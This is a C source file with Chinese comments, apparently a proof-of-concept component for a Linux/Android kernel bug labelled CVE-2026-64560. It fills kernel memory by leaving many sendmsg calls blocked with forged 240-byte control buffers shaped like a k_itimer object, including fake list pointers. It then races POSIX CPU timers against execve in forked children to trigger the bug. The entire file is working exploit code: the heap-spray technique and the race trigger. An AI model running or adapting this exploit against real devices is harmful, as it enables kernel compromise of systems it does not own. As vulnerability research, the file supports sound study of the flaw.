/* cve_2026_64560_ctlspray.c —— 用 sendmsg 的 msg_control(sock_kmalloc) 喷 kmalloc-256
 *
 * 为什么这条路可行：
 *   ___sys_sendmsg 在 ctl_len > sizeof(ctl)=36 时会 sock_kmalloc(sk, ctl_len) 并整段
 *   copy_from_user，然后才 sock_sendmsg。只要 sendmsg 在内核里**阻塞**（接收队列已满），
 *   这块 ctl 缓冲就一直活着 ⇒ 持久、内容可控、长度精确（240 ⇒ kmalloc-256）。
 *
 * 内容布局（对齐 k_itimer 偏移，808SH 实测）：
 *   0x00 cmsghdr{ cmsg_len=240, level=0x1111, type=0x2222 }   ← level!=SOL_SOCKET，scm_send 直接跳过
 *   0x78 it.cpu.entry.next = 0x4141414141414141（未映射 ⇒ DEBUG_LIST 解引用即 fault）
 *   0x80 it.cpu.entry.prev = 0x4141414141414142
 *   0x88 expires=0、0x90 incr=0、0x98 task=0、0xa0 firing=0
 *
 * 用法：THREADS=128 ROUNDS=3 ./cve_2026_64560_ctlspray
 */
#define _GNU_SOURCE
#include <errno.h>
#include <pthread.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/socket.h>
#include <sys/time.h>
#include <sys/wait.h>

static char g_self[256];
static int env_on(const char *k, int d) { const char *v = getenv(k); return v ? atoi(v) : d; }
static void put64(unsigned char *b, int off, unsigned long v) { memcpy(b + off, &v, 8); }
static void burn_cpu_ms(int ms) {
    struct timespec t0, t;
    clock_gettime(CLOCK_MONOTONIC, &t0);
    for (;;) {
        clock_gettime(CLOCK_MONOTONIC, &t);
        long el = (t.tv_sec - t0.tv_sec) * 1000 + (t.tv_nsec - t0.tv_nsec) / 1000000;
        if (el >= ms) break;
        __asm__ volatile("yield" ::: "memory");
    }
}

static int g_fd = -1;
static unsigned char g_ctl[240];

static void *blocker(void *arg) {
    (void)arg;
    char tiny[8] = {0};
    struct iovec iov = { .iov_base = tiny, .iov_len = sizeof(tiny) };
    struct msghdr mh;
    memset(&mh, 0, sizeof(mh));
    mh.msg_iov = &iov;
    mh.msg_iovlen = 1;
    mh.msg_control = g_ctl;
    mh.msg_controllen = sizeof(g_ctl);
    sendmsg(g_fd, &mh, 0);          /* 阻塞：ctl 缓冲在内核里一直活着 */
    return NULL;
}

static int setup_and_spray(int nthreads) {
    int sv[2];
    if (socketpair(AF_UNIX, SOCK_DGRAM, 0, sv) != 0) { perror("socketpair"); return -1; }
    int snd = 4096, rcv = 4096;
    setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
    setsockopt(sv[1], SOL_SOCKET, SO_RCVBUF, &rcv, sizeof(rcv));
    struct timeval tv = { .tv_sec = 20, .tv_usec = 0 };
    setsockopt(sv[0], SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));

    /* 先把接收队列塞满（非阻塞），让后续 sendmsg 阻塞 */
    int fl = fcntl(sv[0], F_GETFL, 0);
    fcntl(sv[0], F_SETFL, fl | O_NONBLOCK);
    char fill[512]; memset(fill, 0x42, sizeof(fill));
    while (send(sv[0], fill, sizeof(fill), MSG_NOSIGNAL) > 0) { }
    fcntl(sv[0], F_SETFL, fl);

    /* 伪造内容 */
    memset(g_ctl, 0, sizeof(g_ctl));
    size_t clen = sizeof(g_ctl);
    memcpy(g_ctl + 0, &clen, 8);            /* cmsg_len = 240 */
    int lvl = 0x1111, typ = 0x2222;
    memcpy(g_ctl + 8, &lvl, 4);
    memcpy(g_ctl + 12, &typ, 4);
    put64(g_ctl, 0x78, 0x4141414141414141UL);
    put64(g_ctl, 0x80, 0x4141414141414142UL);
    put64(g_ctl, 0x88, 0);
    put64(g_ctl, 0x90, 0);
    put64(g_ctl, 0x98, 0);
    put64(g_ctl, 0xa0, 0);

    g_fd = sv[0];
    int ok = 0;
    for (int i = 0; i < nthreads; i++) {
        pthread_t th;
        if (pthread_create(&th, NULL, blocker, NULL) == 0) ok++;
    }
    usleep(200000);                          /* 让它们都进内核阻塞 */
    fprintf(stderr, "[ctl] threads=%d/%d blocked-sendmsg (ctl 240B in kmalloc-256)\n", ok, nthreads);
    return ok;
}

static int helper_main(void) {
    setup_and_spray(env_on("THREADS", 128));

    struct sigevent sev;
    memset(&sev, 0, sizeof(sev));
    sev.sigev_notify = SIGEV_NONE;
    timer_t t = 0;
    if (timer_create(CLOCK_PROCESS_CPUTIME_ID, &sev, &t) == 0) {
        struct itimerspec its;
        memset(&its, 0, sizeof(its));
        its.it_value.tv_nsec = 1000;
        timer_settime(t, 0, &its, NULL);
    }
    burn_cpu_ms(500);
    if (t) timer_delete(t);
    fprintf(stderr, "[ctl] helper done\n");
    return 0;
}

static void *exec_thread(void *arg) {
    (void)arg;
    char *argv[] = { g_self, (char *)"--helper", NULL };
    execve(g_self, argv, environ);
    _exit(111);
}

static int child_attempt(void) {
    struct sigevent sev;
    memset(&sev, 0, sizeof(sev));
    sev.sigev_notify = SIGEV_NONE;
    timer_t t = 0;
    if (timer_create(CLOCK_PROCESS_CPUTIME_ID, &sev, &t) != 0) _exit(112);
    struct itimerspec its;
    memset(&its, 0, sizeof(its));
    its.it_value.tv_nsec = 1000;
    timer_settime(t, 0, &its, NULL);
    pthread_t th;
    if (pthread_create(&th, NULL, exec_thread, NULL) != 0) _exit(113);
    for (;;) pause();
}

int main(int argc, char **argv) {
    if (argc > 1 && strcmp(argv[1], "--helper") == 0) return helper_main();
    ssize_t n = readlink("/proc/self/exe", g_self, sizeof(g_self) - 1);
    if (n <= 0) snprintf(g_self, sizeof(g_self), "%s", "/data/local/tmp/cve_2026_64560_ctlspray");
    else g_self[n] = 0;

    int rounds = env_on("ROUNDS", 3), children = env_on("CHILDREN", 1);
    fprintf(stderr, "[ctl] rounds=%d children=%d threads=%d\n", rounds, children, env_on("THREADS", 128));
    for (int r = 0; r < rounds; r++) {
        pid_t pids[16];
        if (children > 16) children = 16;
        for (int c = 0; c < children; c++) {
            pid_t p = fork();
            if (p == 0) child_attempt();
            pids[c] = p;
        }
        for (int c = 0; c < children; c++) if (pids[c] > 0) waitpid(pids[c], NULL, 0);
        fprintf(stderr, "[ctl] round %d/%d alive\n", r, rounds);
    }
    fprintf(stderr, "[ctl] done, no observable crash\n");
    return 0;
}
